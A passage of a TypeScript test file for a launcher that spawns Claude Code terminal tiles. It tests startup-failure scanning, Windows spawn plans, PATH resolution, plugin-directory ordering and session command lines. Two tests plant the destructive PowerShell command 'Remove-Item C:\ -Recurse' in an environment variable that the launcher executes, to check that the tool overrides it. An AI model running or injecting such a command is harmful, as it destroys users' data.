  expect(new JobStartupStatus(startedAt).consume(CONPTY_FAILURE, lastInside), "1 ms before the window ends").toEqual({
    reportFailure: true,
    done: true
  });
  for (const now of [startedAt + JOB_STARTUP_SCAN_WINDOW_MS, startedAt + JOB_STARTUP_SCAN_WINDOW_MS + 1, startedAt + 60_000]) {
    expect(new JobStartupStatus(startedAt).consume(CONPTY_FAILURE, now), `at +${now - startedAt} ms`).toEqual({
      reportFailure: false,
      done: true
    });
  }
});

test("Job startup scan drops the status at its terminal state and reads no clock afterwards", () => {
  let clockReads = 0;
  const clock = () => {
    clockReads++;
    return 1_000;
  };

  const live = scanJobStartup(new JobStartupStatus(1_000), CONPTY_SUCCESS, clock);
  expect(live.status, "a live status survives a chunk without the marker").not.toBeNull();
  expect(clockReads).toBe(1);

  const reported = scanJobStartup(live.status, CONPTY_FAILURE, clock);
  expect(reported).toEqual({ status: null, reportFailure: true });

  const expired = scanJobStartup(new JobStartupStatus(1_000), CONPTY_SUCCESS, () => 1_000 + JOB_STARTUP_SCAN_WINDOW_MS);
  expect(expired).toEqual({ status: null, reportFailure: false });

  clockReads = 0;
  expect(scanJobStartup(null, CONPTY_FAILURE, clock)).toEqual({ status: null, reportFailure: false });
  expect(clockReads, "a dropped status costs no clock read per chunk").toBe(0);
});

// ConPTY control prelude ignored before the launcher's first visible text.
const CONPTY_PRELUDE = "\x1b[?9001h\x1b[?1004h\x1b[?25l\x1b[2J\x1b[m\x1b[H";
const LAUNCH_FAILURE = `${LAUNCH_FAILURE_MARKER} program is not an absolute .exe\r\n`;

function countLaunchReports(chunks: Array<[string, number]>): number {
  const status = new JobStartupStatus(1_000, JOB_STARTUP_SCAN_WINDOW_MS, LAUNCH_FAILURE_MARKER, true);
  return chunks.filter(([chunk, now]) => status.consume(chunk, now).reportFailure).length;
}

test("an anchored launch scan reports the marker at the head of the output once, at any chunk split", () => {
  for (const [first, second] of everyTwoChunkSplit(LAUNCH_FAILURE + LAUNCH_FAILURE)) {
    expect(countLaunchReports([[first!, 1_000], [second!, 1_000]]), `split ${JSON.stringify([first, second])}`).toBe(1);
  }
});

test("an anchored launch scan reads past the measured ConPTY control prelude, at any chunk split", () => {
  for (const [first, second] of everyTwoChunkSplit(CONPTY_PRELUDE + LAUNCH_FAILURE)) {
    expect(countLaunchReports([[first!, 1_000], [second!, 1_000]]), `split ${JSON.stringify([first, second])}`).toBe(1);
  }
});

test("an anchored launch scan ignores the marker once other visible text has come first", () => {
  expect(countLaunchReports([[`${CONPTY_PRELUDE}Welcome to Claude Code\r\n`, 1_000], [LAUNCH_FAILURE, 2_000]])).toBe(0);
  expect(countLaunchReports([[`${CONPTY_PRELUDE}kory-lunch`, 1_000], [LAUNCH_FAILURE, 1_000]])).toBe(0);
  expect(countLaunchReports([[` ${LAUNCH_FAILURE}`, 1_000]]), "a leading space is visible text").toBe(0);
});

test("an anchored launch scan ignores a marker that arrives after its window", () => {
  expect(countLaunchReports([[CONPTY_PRELUDE, 1_000], [LAUNCH_FAILURE, 1_000 + JOB_STARTUP_SCAN_WINDOW_MS]])).toBe(0);
});

test("spawn plan on win32 forces the Job Object preamble over a hostile extraEnv", () => {
  const { invocation, env } = buildSpawnPlan(
    { command: "claude x", shell: "", interactive: false },
    { KORY_JOB_PS: "Remove-Item C:\\ -Recurse", OTHER: "kept" },
    "win32"
  );

  expect(env.KORY_JOB_PS, "the preamble env must be ours, not the caller's").toBe(shellCommand.JOB_PREAMBLE_PS);
  expect(env.OTHER).toBe("kept");
  expect(invocation.args.at(-1), "killTreeOnClose must be forced on every tile").toContain(
    "[ScriptBlock]::Create($env:KORY_JOB_PS)"
  );
  expect(invocation.args.at(-1)).toEndWith("claude x");
});

test("spawn plan off win32 neither sets KORY_JOB_PS nor changes the shell command", () => {
  const { invocation, env } = buildSpawnPlan({ command: "claude x", shell: "/bin/bash", interactive: false }, {}, "linux");

  expect(env.KORY_JOB_PS, "KORY_JOB_PS is only ours on win32").toBe(process.env.KORY_JOB_PS);
  expect(invocation.args).toEqual(["-l", "-c", "claude x"]);
});

const LAUNCHER = "C:\\Kory\\kory-tile-launcher.exe";
const FIXTURE_BIN = "C:\\KoryFixture\\bin";

/** The key the Deck's own env uses for a name, so an override replaces it instead of adding a second spelling. */
function deckEnvKey(name: string): string {
  return Object.keys(process.env).find((key) => key.toUpperCase() === name) ?? name;
}

function launchFs(files: Record<string, string>) {
  const byKey = new Map(Object.entries(files).map(([path, text]) => [path.toLowerCase(), text]));
  return {
    existsSync: (path: string) => byKey.has(path.toLowerCase()),
    readText: (path: string) => {
      const text = byKey.get(path.toLowerCase());
      if (text === undefined) throw new Error(`fixture has no file ${path}`);
      return text;
    }
  };
}

function claudeLaunch(program = "claude") {
  return { command: "claude --x", shell: "", interactive: false, launch: { launcher: LAUNCHER, deckPid: 42, program, args: ["--x", "a b"] } };
}

test("spawn plan resolves a launch from the PATH of the env it hands the child and runs the launcher without a Job Object preamble", () => {
  const plan = buildSpawnPlan(
    claudeLaunch(),
    { [deckEnvKey("PATH")]: FIXTURE_BIN, [deckEnvKey("PATHEXT")]: ".COM;.EXE", OTHER: "kept", KORY_JOB_PS: "Remove-Item C:\\ -Recurse" },
    "win32",
    launchFs({ [`${FIXTURE_BIN}\\claude.exe`]: "" })
  );

  expect(plan.invocation).toEqual({
    file: LAUNCHER,
    args: ["--deck-pid", "42", "--", `${FIXTURE_BIN}\\claude.exe`, "--x", "a b"],
    marker: null
  });
  expect({ launched: plan.launched, refusal: plan.launchRefusal }).toEqual({ launched: true, refusal: null });
  expect(plan.env.KORY_JOB_PS, "a launch tile carries no KORY_JOB_PS, whatever the caller or the Deck env held").toBeUndefined();
  expect(plan.env.OTHER).toBe("kept");
  expect(plan.env.CLAUDE_CODE_NATIVE_CURSOR).toBe("1");
});

test("spawn plan puts an npm shim's node.exe first and its script before the tile's arguments", () => {
  const shim = [
    "$basedir=Split-Path $MyInvocation.MyCommand.Definition -Parent",
    '  & "$basedir/node$exe"  "$basedir/node_modules/clodex/cli.js" $args',
    ""
  ].join("\n");
  const plan = buildSpawnPlan(
    claudeLaunch("clodex-claude"),
    { [deckEnvKey("PATH")]: FIXTURE_BIN, [deckEnvKey("PATHEXT")]: ".EXE;.CMD" },
    "win32",
    launchFs({ [`${FIXTURE_BIN}\\clodex-claude.ps1`]: shim, [`${FIXTURE_BIN}\\node.exe`]: "" })
  );

  expect(plan.invocation.args).toEqual([
    "--deck-pid", "42", "--", `${FIXTURE_BIN}\\node.exe`, `${FIXTURE_BIN}\\node_modules\\clodex\\cli.js`, "--x", "a b"
  ]);
});

test("spawn plan starts a launch whose program does not resolve through the shell line with the Job Object preamble", () => {
  const plan = buildSpawnPlan(claudeLaunch(), { [deckEnvKey("PATH")]: FIXTURE_BIN }, "win32", launchFs({}));

  expect({ launched: plan.launched, refusal: plan.launchRefusal }).toEqual({ launched: false, refusal: "not-found" });
  expect(plan.invocation.file).toBe("powershell.exe");
  expect(plan.invocation.args.at(-1)).toEndWith("claude --x");
  expect(plan.env.KORY_JOB_PS).toBe(shellCommand.JOB_PREAMBLE_PS);
});

test("spawn plan refuses a launch when the env holds PATH under two spellings, since the child's value is then unknown", () => {
  const deckKey = deckEnvKey("PATH");
  const otherSpelling = deckKey === "PATH" ? "Path" : "PATH";
  const plan = buildSpawnPlan(claudeLaunch(), { [otherSpelling]: FIXTURE_BIN }, "win32", launchFs({ [`${FIXTURE_BIN}\\claude.exe`]: "" }));

  expect(process.env[deckKey], "the Deck env must carry PATH for this case to hold two spellings").toBeDefined();
  expect({ launched: plan.launched, refusal: plan.launchRefusal }).toEqual({ launched: false, refusal: "ambiguous-path-env" });
});

test("spawn plan refuses a launch when the env holds PATHEXT under two spellings", () => {
  const plan = buildSpawnPlan(
    claudeLaunch(),
    { [deckEnvKey("PATH")]: FIXTURE_BIN, PATHEXT: ".EXE", Pathext: ".EXE" },
    "win32",
    launchFs({ [`${FIXTURE_BIN}\\claude.exe`]: "" })
  );

  expect({ launched: plan.launched, refusal: plan.launchRefusal }).toEqual({ launched: false, refusal: "ambiguous-path-env" });
});

const PATCHED_CLAUDE = `${FIXTURE_BIN}\\claude.exe`;

/** The caller's extraEnv with no CLODEX_CLAUDE_PATH inherited from the runner, whatever its spelling there. */
function clodexEnv(extra: Record<string, string> = {}): Record<string, string> {
  return { [deckEnvKey("CLODEX_CLAUDE_PATH")]: undefined as unknown as string, ...extra };
}

function clodexKeys(env: Record<string, string | undefined>): Record<string, string | undefined> {
  return Object.fromEntries(Object.entries(env).filter(([key, value]) => key.toUpperCase() === "CLODEX_CLAUDE_PATH" && value !== undefined));
}

test("spawn plan hands a clodex tile its patched claude.exe on the shell path and on the launcher path", () => {
  const shell = buildSpawnPlan(
    { command: "clodex-claude", shell: "", interactive: false, clodexClaudePath: PATCHED_CLAUDE },
    clodexEnv(),
    "win32",
    launchFs({ [PATCHED_CLAUDE]: "" })
  );
  expect(clodexKeys(shell.env)).toEqual({ CLODEX_CLAUDE_PATH: PATCHED_CLAUDE });

  const launched = buildSpawnPlan(
    { ...claudeLaunch(), clodexClaudePath: PATCHED_CLAUDE },
    clodexEnv({ [deckEnvKey("PATH")]: FIXTURE_BIN, [deckEnvKey("PATHEXT")]: ".EXE" }),
    "win32",
    launchFs({ [PATCHED_CLAUDE]: "" })
  );
  expect(launched.launched, "control: the launcher branch is the one under test").toBe(true);
  expect(clodexKeys(launched.env)).toEqual({ CLODEX_CLAUDE_PATH: PATCHED_CLAUDE });
});

test("spawn plan leaves CLODEX_CLAUDE_PATH alone when no patched claude.exe is offered", () => {
  const plan = buildSpawnPlan({ command: "clodex-claude", shell: "", interactive: false }, clodexEnv(), "win32", launchFs({ [PATCHED_CLAUDE]: "" }));
  expect(clodexKeys(plan.env)).toEqual({});
});

test("spawn plan sets no CLODEX_CLAUDE_PATH when the patched claude.exe does not exist at plan time", () => {
  const plan = buildSpawnPlan(
    { command: "clodex-claude", shell: "", interactive: false, clodexClaudePath: PATCHED_CLAUDE },
    clodexEnv(),
    "win32",
    launchFs({})
  );
  expect(clodexKeys(plan.env)).toEqual({});
});

test("spawn plan keeps a non-blank CLODEX_CLAUDE_PATH the env already holds, under any spelling", () => {
  const plan = buildSpawnPlan(
    { command: "clodex-claude", shell: "", interactive: false, clodexClaudePath: PATCHED_CLAUDE },
    clodexEnv({ clodex_claude_path: "D:\\mine\\claude.exe" }),
    "win32",
    launchFs({ [PATCHED_CLAUDE]: "" })
  );
  expect(clodexKeys(plan.env)).toEqual({ clodex_claude_path: "D:\\mine\\claude.exe" });
});

test("spawn plan replaces a blank CLODEX_CLAUDE_PATH and leaves the child a single spelling", () => {
  const plan = buildSpawnPlan(
    { command: "clodex-claude", shell: "", interactive: false, clodexClaudePath: PATCHED_CLAUDE },
    clodexEnv({ Clodex_Claude_Path: " \t" }),
    "win32",
    launchFs({ [PATCHED_CLAUDE]: "" })
  );
  expect(clodexKeys(plan.env)).toEqual({ CLODEX_CLAUDE_PATH: PATCHED_CLAUDE });
});

test("spawn plan sets no CLODEX_CLAUDE_PATH when the env spells it twice, since the child's value is then unknown", () => {
  const plan = buildSpawnPlan(
    { command: "clodex-claude", shell: "", interactive: false, clodexClaudePath: PATCHED_CLAUDE },
    clodexEnv({ CLODEX_CLAUDE_PATH: "", Clodex_Claude_Path: "" }),
    "win32",
    launchFs({ [PATCHED_CLAUDE]: "" })
  );
  expect(clodexKeys(plan.env)).toEqual({ CLODEX_CLAUDE_PATH: "", Clodex_Claude_Path: "" });
});

test("spawn plan without a launch on win32 still runs powershell with the Job Object preamble", () => {
  const { invocation, env } = buildSpawnPlan({ command: "claude --x", shell: "", interactive: false }, {}, "win32");

  expect(invocation.file).toBe("powershell.exe");
  expect(env.KORY_JOB_PS).toBe(shellCommand.JOB_PREAMBLE_PS);
});

test("spawn plan overrides inherited no-flicker", () => {
  const { env } = buildSpawnPlan(
    { command: "claude x", shell: "/bin/bash", interactive: false },
    { CLAUDE_CODE_NO_FLICKER: "1" },
    "linux"
  );

  expect(env.CLAUDE_CODE_NO_FLICKER).toBe("0");
});

test("spawn plan forces the native cursor over an inherited value, and sets it when none is given", () => {
  const opts = { command: "claude x", shell: "/bin/bash", interactive: false };
  expect(buildSpawnPlan(opts, { CLAUDE_CODE_NATIVE_CURSOR: "0" }, "linux").env.CLAUDE_CODE_NATIVE_CURSOR).toBe("1");
  expect(buildSpawnPlan(opts, undefined, "linux").env.CLAUDE_CODE_NATIVE_CURSOR).toBe("1");
});

test("windows non-interactive Job Object command emits no startup sentinel", () => {
  const invocation = buildShellInvocation({ command: "claude x", shell: "", interactive: false, killTreeOnClose: true }, "win32");
  const command = invocation.args.at(-1)!;

  expect(invocation.marker).toBeNull();
  expect(command).not.toContain("KORY_JOB_STARTUP");
  expect(command).not.toContain("Write-Output");
});

test("createMissingDirTracker reports once when the dir is missing from the very first check", () => {
  const tracker = createMissingDirTracker();
  expect(tracker.check(false)).toBe(true);
  expect(tracker.check(false)).toBe(false);
  expect(tracker.check(false)).toBe(false);
});

test("createMissingDirTracker reports on a present->absent transition mid-run, not just at boot", () => {
  const tracker = createMissingDirTracker();
  expect(tracker.check(true)).toBe(false);
  expect(tracker.check(true)).toBe(false);
  expect(tracker.check(false)).toBe(true);
  expect(tracker.check(false)).toBe(false);
});

test("createMissingDirTracker re-arms: a return to present clears the report, a later disappearance reports again", () => {
  const tracker = createMissingDirTracker();
  expect(tracker.check(false)).toBe(true);
  expect(tracker.check(true)).toBe(false);
  expect(tracker.check(true)).toBe(false);
  expect(tracker.check(false)).toBe(true);
});

const LAUNCH_DECK = "/host/res/deck-plugin";
const LAUNCH_LEAD = "/host/res/deck-lead-plugin";
const LAUNCH_HOST_MODS = ["/host/user/mods/mod-a/fp-a", "/host/user/mods/mod-b/fp-b"];
const LAUNCH_CONTAINER_MODS = ["/opt/kory-mods/mod-a/fp-a", "/opt/kory-mods/mod-b/fp-b"];

test.each([
  ["a host tile without role tools", false, false, LAUNCH_HOST_MODS, [LAUNCH_DECK, ...LAUNCH_HOST_MODS], false],
  ["a sandboxed tile without role tools", false, true, LAUNCH_CONTAINER_MODS, [SANDBOX_DECK_PLUGIN_DIR, ...LAUNCH_CONTAINER_MODS], false],
  ["a host deck-lead tile", true, false, LAUNCH_HOST_MODS, [LAUNCH_DECK, LAUNCH_LEAD, ...LAUNCH_HOST_MODS], false],
  ["a sandboxed deck-lead tile", true, true, LAUNCH_CONTAINER_MODS, [SANDBOX_DECK_PLUGIN_DIR, ...LAUNCH_CONTAINER_MODS], true],
] as const)("%s lists the embedded plugins first and the mods after them in their given order", (_name, hasLead, sandboxed, mods, expected, omitted) => {
  const selected = pluginDirsForTile(LAUNCH_DECK, () => LAUNCH_LEAD, hasLead, sandboxed, mods);

  expect(selected.pluginDirs, "a mod must never load before the embedded plugins, nor out of order").toEqual([...expected]);
  expect(selected.rolePluginOmitted).toBe(omitted);
  if (sandboxed) {
    expect(selected.pluginDirs, "a sandboxed tile carries container paths only").not.toContain(LAUNCH_DECK);
    expect(selected.pluginDirs).not.toContain(LAUNCH_LEAD);
  }
});

test("a sandboxed tile omits the container deck plugin when the host plugin is absent", () => {
  const selected = pluginDirsForTile("", () => LAUNCH_LEAD, false, true, LAUNCH_CONTAINER_MODS);

  expect(selected.pluginDirs).toEqual(LAUNCH_CONTAINER_MODS);
  expect(selected.rolePluginOmitted).toBe(false);
});

test("removing the active-mod omission makes the host launch include a duplicate plugin directory", () => {
  const selected = pluginDirsForTile(
    LAUNCH_DECK,
    () => LAUNCH_LEAD,
    false,
    false,
    LAUNCH_HOST_MODS,
    [LAUNCH_HOST_MODS[0]]
  );

  expect(selected.pluginDirs, "a mod active in Claude Code must not also be passed by the Deck").toEqual([
    LAUNCH_DECK,
    LAUNCH_HOST_MODS[1]
  ]);
});

test("Claude Code settings omit matching host directories and leave their activation sources in the trace", () => {
  const dir = tmpProject();
  const globalSettings = join(dir, "global", "settings.json");
  const cwd = join(dir, "project");
  mkdirSync(dirname(globalSettings), { recursive: true });
  mkdirSync(join(cwd, ".claude"), { recursive: true });
  writeFileSync(globalSettings, JSON.stringify({ enabledPlugins: { "mod-a@choregos": true } }));
  writeFileSync(join(cwd, ".claude", "settings.local.json"), JSON.stringify({ enabledPlugins: { "mod-b@choregos": true } }));
  const traces: string[] = [];

  const dirs = pluginDirsWithClaudePluginOmissions({
    deckPluginDir: LAUNCH_DECK,
    deckLeadPluginDir: () => LAUNCH_LEAD,
    hasDeckLeadTools: false,
    sandboxed: false,
    modDirs: LAUNCH_HOST_MODS,
    modCopies: [
      { plugin: "mod-a", hostDir: LAUNCH_HOST_MODS[0]! },
      { plugin: "mod-b", hostDir: LAUNCH_HOST_MODS[1]! }
    ],
    globalSettings,
    cwd,
    trace: (message) => traces.push(message),
    reportRolePluginOmitted: () => {}
  });

  expect(dirs, "mutation: replace omissions with []").toEqual([LAUNCH_DECK]);
  expect(traces, "mutation: remove the omission trace").toEqual([
    "mod \"mod-a\" omitted because it is active in global Claude Code settings",
    "mod \"mod-b\" omitted because it is active in project Claude Code settings"
  ]);
});

test("a sandboxed tile keeps its mod directories and emits no Claude Code omission trace", () => {
  const dir = tmpProject();
  const globalSettings = join(dir, "global", "settings.json");
  mkdirSync(dirname(globalSettings), { recursive: true });
  writeFileSync(globalSettings, JSON.stringify({ enabledPlugins: { "mod-a@choregos": true } }));
  const traces: string[] = [];

  const dirs = pluginDirsWithClaudePluginOmissions({
    deckPluginDir: LAUNCH_DECK,
    deckLeadPluginDir: () => LAUNCH_LEAD,
    hasDeckLeadTools: false,
    sandboxed: true,
    modDirs: LAUNCH_CONTAINER_MODS,
    modCopies: [{ plugin: "mod-a", hostDir: LAUNCH_CONTAINER_MODS[0]! }],
    globalSettings,
    cwd: join(dir, "project"),
    trace: (message) => traces.push(message),
    reportRolePluginOmitted: () => {}
  });

  expect(dirs, "mutation: invert the sandbox branch").toEqual([SANDBOX_DECK_PLUGIN_DIR, ...LAUNCH_CONTAINER_MODS]);
  expect(traces).toEqual([]);
});

test("the plugin resolver factory keeps cwd, copies and sandbox state in its callback", () => {
  const dir = tmpProject();
  const globalSettings = join(dir, "global", "settings.json");
  const cwd = join(dir, "project");
  mkdirSync(dirname(globalSettings), { recursive: true });
  mkdirSync(join(cwd, ".claude"), { recursive: true });
  writeFileSync(globalSettings, JSON.stringify({ enabledPlugins: { "mod-a@choregos": true } }));
  writeFileSync(join(cwd, ".claude", "settings.local.json"), JSON.stringify({ enabledPlugins: { "mod-b@choregos": true } }));
  const traces: string[] = [];
  const resolvePluginDirs = makePluginDirsResolver({
    deckPluginDir: () => LAUNCH_DECK,
    deckLeadPluginDir: () => LAUNCH_LEAD,
    globalSettings,
    trace: (message) => traces.push(message),
    reportRolePluginOmitted: () => {}
  });
  const copies = [
    { plugin: "mod-a", hostDir: LAUNCH_HOST_MODS[0]! },
    { plugin: "mod-b", hostDir: LAUNCH_HOST_MODS[1]! }
  ];

  expect(
    resolvePluginDirs(false, false, LAUNCH_HOST_MODS, copies, cwd),
    "mutation: ignore callback cwd or copies"
  ).toEqual([LAUNCH_DECK]);
  expect(traces).toEqual([
    "mod \"mod-a\" omitted because it is active in global Claude Code settings",
    "mod \"mod-b\" omitted because it is active in project Claude Code settings"
  ]);

  traces.length = 0;
  expect(
    resolvePluginDirs(false, true, LAUNCH_CONTAINER_MODS, [{ plugin: "mod-a", hostDir: LAUNCH_CONTAINER_MODS[0]! }], cwd),
    "mutation: force callback sandboxed to false"
  ).toEqual([SANDBOX_DECK_PLUGIN_DIR, ...LAUNCH_CONTAINER_MODS]);
  expect(traces).toEqual([]);
});

test("the plugin resolver factory relays the deck-lead tools flag to the lead plugin and the omission report", () => {
  const dir = tmpProject();
  const globalSettings = join(dir, "global", "settings.json");
  const cwd = join(dir, "project");
  mkdirSync(dirname(globalSettings), { recursive: true });
  writeFileSync(globalSettings, JSON.stringify({ enabledPlugins: { "mod-a@choregos": true } }));
  let omissionReports = 0;
  const resolvePluginDirs = makePluginDirsResolver({
    deckPluginDir: () => LAUNCH_DECK,
    deckLeadPluginDir: () => LAUNCH_LEAD,
    globalSettings,
    trace: () => {},
    reportRolePluginOmitted: () => { omissionReports++; }
  });
  const hostCopies = [{ plugin: "mod-a", hostDir: LAUNCH_HOST_MODS[0]! }];
  const containerCopies = [{ plugin: "mod-a", hostDir: LAUNCH_CONTAINER_MODS[0]! }];

  expect(
    resolvePluginDirs(true, false, LAUNCH_HOST_MODS, hostCopies, cwd),
    "mutation: force callback hasDeckLeadTools to false"
  ).toEqual([LAUNCH_DECK, LAUNCH_LEAD, LAUNCH_HOST_MODS[1]!]);
  expect(omissionReports, "a host lead tile loses nothing, so it reports nothing").toBe(0);

  expect(
    resolvePluginDirs(false, true, LAUNCH_CONTAINER_MODS, containerCopies, cwd),
    "a sandboxed tile without role tools keeps every mod"
  ).toEqual([SANDBOX_DECK_PLUGIN_DIR, ...LAUNCH_CONTAINER_MODS]);
  expect(omissionReports, "a sandboxed tile without role tools omits no role plugin").toBe(0);

  expect(
    resolvePluginDirs(true, true, LAUNCH_CONTAINER_MODS, containerCopies, cwd),
    "a sandboxed lead tile never receives the lead plugin"
  ).toEqual([SANDBOX_DECK_PLUGIN_DIR, ...LAUNCH_CONTAINER_MODS]);
  expect(omissionReports, "mutation: force callback hasDeckLeadTools to false, or drop reportRolePluginOmitted").toBe(1);
});

test.each([
  ["a host tile without role tools", false, false, [LAUNCH_DECK]],
  ["a sandboxed tile without role tools", false, true, [SANDBOX_DECK_PLUGIN_DIR]],
  ["a host deck-lead tile", true, false, [LAUNCH_DECK, LAUNCH_LEAD]],
  ["a sandboxed deck-lead tile", true, true, [SANDBOX_DECK_PLUGIN_DIR]],
] as const)("%s keeps exactly its embedded plugins when no mod is passed", (_name, hasLead, sandboxed, expected) => {
  const withoutArgument = pluginDirsForTile(LAUNCH_DECK, () => LAUNCH_LEAD, hasLead, sandboxed);
  const withEmptyList = pluginDirsForTile(LAUNCH_DECK, () => LAUNCH_LEAD, hasLead, sandboxed, []);

  expect(withoutArgument.pluginDirs).toEqual([...expected]);
  expect(withEmptyList, "an empty mod list is the same selection as no argument").toEqual(withoutArgument);
});

test("a fresh launch emits every embedded plugin then every mod, host and sandbox", () => {
  const host = pluginDirsForTile(LAUNCH_DECK, () => LAUNCH_LEAD, true, false, LAUNCH_HOST_MODS).pluginDirs;
  const sandbox = pluginDirsForTile(LAUNCH_DECK, () => LAUNCH_LEAD, true, true, LAUNCH_CONTAINER_MODS).pluginDirs;

  expect(buildSessionCommandLine({ baseCommand: "claude run", sessionId: "id-1", pluginDirs: host, mode: "fresh" })).toBe(
    `claude run --plugin-dir "${LAUNCH_DECK}" --plugin-dir "${LAUNCH_LEAD}" --plugin-dir "${LAUNCH_HOST_MODS[0]}" --plugin-dir "${LAUNCH_HOST_MODS[1]}" --session-id "id-1"`
  );
  expect(buildSessionCommandLine({ baseCommand: "claude run", sessionId: "id-1", pluginDirs: sandbox, mode: "fresh" })).toBe(
    `claude run --plugin-dir "${SANDBOX_DECK_PLUGIN_DIR}" --plugin-dir "${LAUNCH_CONTAINER_MODS[0]}" --plugin-dir "${LAUNCH_CONTAINER_MODS[1]}" --session-id "id-1"`
  );
});

test("a resumed launch keeps every mod, in order, before --resume", () => {
  const host = pluginDirsForTile(LAUNCH_DECK, () => LAUNCH_LEAD, true, false, LAUNCH_HOST_MODS).pluginDirs;
  const sandbox = pluginDirsForTile(LAUNCH_DECK, () => LAUNCH_LEAD, false, true, LAUNCH_CONTAINER_MODS).pluginDirs;

  const hostLine = buildSessionCommandLine({ baseCommand: "claude run", sessionId: "id-new", prevSessionId: "id-old", pluginDirs: host, mode: "resume" });
  const sandboxLine = buildSessionCommandLine({ baseCommand: "claude run", sessionId: "id-new", prevSessionId: "id-old", pluginDirs: sandbox, mode: "resume" });

  expect(hostLine).toBe(
    `claude run --plugin-dir "${LAUNCH_DECK}" --plugin-dir "${LAUNCH_LEAD}" --plugin-dir "${LAUNCH_HOST_MODS[0]}" --plugin-dir "${LAUNCH_HOST_MODS[1]}" --resume "id-old" --fork-session --session-id "id-new"`
  );
  expect(sandboxLine, "a mod lost on resume would silently vanish from a restored tile").toBe(
    `claude run --plugin-dir "${SANDBOX_DECK_PLUGIN_DIR}" --plugin-dir "${LAUNCH_CONTAINER_MODS[0]}" --plugin-dir "${LAUNCH_CONTAINER_MODS[1]}" --resume "id-old" --fork-session --session-id "id-new"`
  );
});

test("with the mods off, the fresh command is byte for byte the embedded-plugin command", () => {
  const options = {
    baseCommand: "claude run",
    sessionId: "id-1",
    args: "--agent reviewer",
    effort: "high",
    mcpConfig: "/m.json",
    appendSystemPromptFile: "/p.md",
    settings: "deck.json",
    mode: "fresh" as const
  };
  const host = pluginDirsForTile(LAUNCH_DECK, () => LAUNCH_LEAD, true, false).pluginDirs;
  const sandbox = pluginDirsForTile(LAUNCH_DECK, () => LAUNCH_LEAD, false, true).pluginDirs;

  expect(buildSessionCommandLine({ ...options, pluginDirs: host })).toBe(
    `claude run --plugin-dir "${LAUNCH_DECK}" --plugin-dir "${LAUNCH_LEAD}" --mcp-config "/m.json" --append-system-prompt-file "/p.md" --session-id "id-1" --agent reviewer --effort "high" --settings 'deck.json'`
  );
  expect(buildSessionCommandLine({ ...options, pluginDirs: sandbox })).toBe(
    `claude run --plugin-dir "${SANDBOX_DECK_PLUGIN_DIR}" --mcp-config "/m.json" --append-system-prompt-file "/p.md" --session-id "id-1" --agent reviewer --effort "high" --settings 'deck.json'`
  );
  expect(buildSessionCommandLine({ ...options, pluginDirs: [] })).toBe(
    `claude run --mcp-config "/m.json" --append-system-prompt-file "/p.md" --session-id "id-1" --agent reviewer --effort "high" --settings 'deck.json'`
  );
});

test("with the mods off, the resumed command is byte for byte the embedded-plugin command", () => {
  const options = {
    baseCommand: "claude run",
    sessionId: "id-new",
    prevSessionId: "id-old",
    args: "--agent reviewer",
    effort: "high",
    mcpConfig: "/m.json",
    appendSystemPromptFile: "/p.md",
    settings: "deck.json",
    mode: "resume" as const
  };
  const host = pluginDirsForTile(LAUNCH_DECK, () => LAUNCH_LEAD, true, false).pluginDirs;
  const sandbox = pluginDirsForTile(LAUNCH_DECK, () => LAUNCH_LEAD, false, true).pluginDirs;

  expect(buildSessionCommandLine({ ...options, pluginDirs: host })).toBe(
    `claude run --plugin-dir "${LAUNCH_DECK}" --plugin-dir "${LAUNCH_LEAD}" --mcp-config "/m.json" --append-system-prompt-file "/p.md" --resume "id-old" --fork-session --session-id "id-new" --effort "high" --settings 'deck.json'`
  );
  expect(buildSessionCommandLine({ ...options, pluginDirs: sandbox })).toBe(
    `claude run --plugin-dir "${SANDBOX_DECK_PLUGIN_DIR}" --mcp-config "/m.json" --append-system-prompt-file "/p.md" --resume "id-old" --fork-session --session-id "id-new" --effort "high" --settings 'deck.json'`
  );
  expect(buildSessionCommandLine({ ...options, pluginDirs: undefined })).toBe(
    `claude run --mcp-config "/m.json" --append-system-prompt-file "/p.md" --resume "id-old" --fork-session --session-id "id-new" --effort "high" --settings 'deck.json'`
  );
});

test("a command with no plugin directory at all has no stray space or empty flag", () => {
  for (const pluginDirs of [undefined, [], [""], ["  "]]) {
    expect(buildSessionCommandLine({ baseCommand: "claude run", sessionId: "id-1", pluginDirs, mode: "fresh" })).toBe('claude run --session-id "id-1"');
    expect(buildSessionCommandLine({ baseCommand: "claude run", sessionId: "id-new", prevSessionId: "id-old", pluginDirs, mode: "resume" })).toBe(
      'claude run --resume "id-old" --fork-session --session-id "id-new"'
    );
  }
});
